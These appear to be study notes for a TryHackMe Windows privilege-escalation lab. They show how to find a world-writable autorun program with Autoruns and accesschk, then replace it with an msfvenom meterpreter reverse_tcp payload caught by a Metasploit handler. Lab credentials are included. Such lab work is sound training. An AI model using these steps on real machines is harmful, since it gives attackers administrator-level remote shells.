AutoRun : https://learn.microsoft.com/en-us/sysinternals/downloads/autoruns

PowerUp: https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc

Accesschk: https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk


On https://tryhackme.com/room/windowsprivescarena

- rdesktop ip -g 95%
- This command is used to connect to a windows machine to take a remote desktop connection.
- username: user
- password: password321
- admin creds
- username: TCM
- password: Hacker123


### Detection

1. Open command prompt and type: **C:\Users\User\Desktop\Tools\Autoruns\Autoruns64.exe**  
2. In Autoruns, click on the ‘Logon’ tab.  
3. From the listed results, notice that the “My Program” entry is pointing to “C:\Program Files\Autorun Program\program.exe”.  
4. In command prompt type: **C:\Users\User\Desktop\Tools\Accesschk\accesschk64.exe -wvu "C:\Program Files\Autorun Program"  
5. -v is for verbosity, -w is for to only show items that have write access, - u is for to ignore the errors
6. From the output, notice that the “Everyone” user group has “FILE_ALL_ACCESS” permission on the “program.exe” file.

### Exploitation

Kali VM

1. Open an additional command prompt and type: **msfvenom -p windows/meterpreter/reverse_tcp lhost=kaliip -f exe -o program.exe  
2. Open command prompt and type: **msfconsole**  
3. In Metasploit (msf > prompt) type: **use multi/handler**  
4. In Metasploit (msf > prompt) type: **set payload windows/meterpreter/reverse_tcp**  
5. In Metasploit (msf > prompt) type: **set lhost kaliip 
6. In Metasploit (msf > prompt) type: **run**  
7. Copy the generated file, program.exe, to the Windows VM.
8. pyhton -m SimpleHTTPServer 80

Windows VM

1. you directly download by going to the browser and searching for the ip
2. Place program.exe in ‘**C:\Program Files\Autorun Program**’.  
3. To simulate the privilege escalation effect, logoff and then log back on as an administrator user.

Kali VM

1. Wait for a new session to open in Metasploit.  
2. In Metasploit (msf > prompt) type: sessions -i sessionid  
3. To confirm that the attack succeeded, in Metasploit (msf > prompt) type: getuid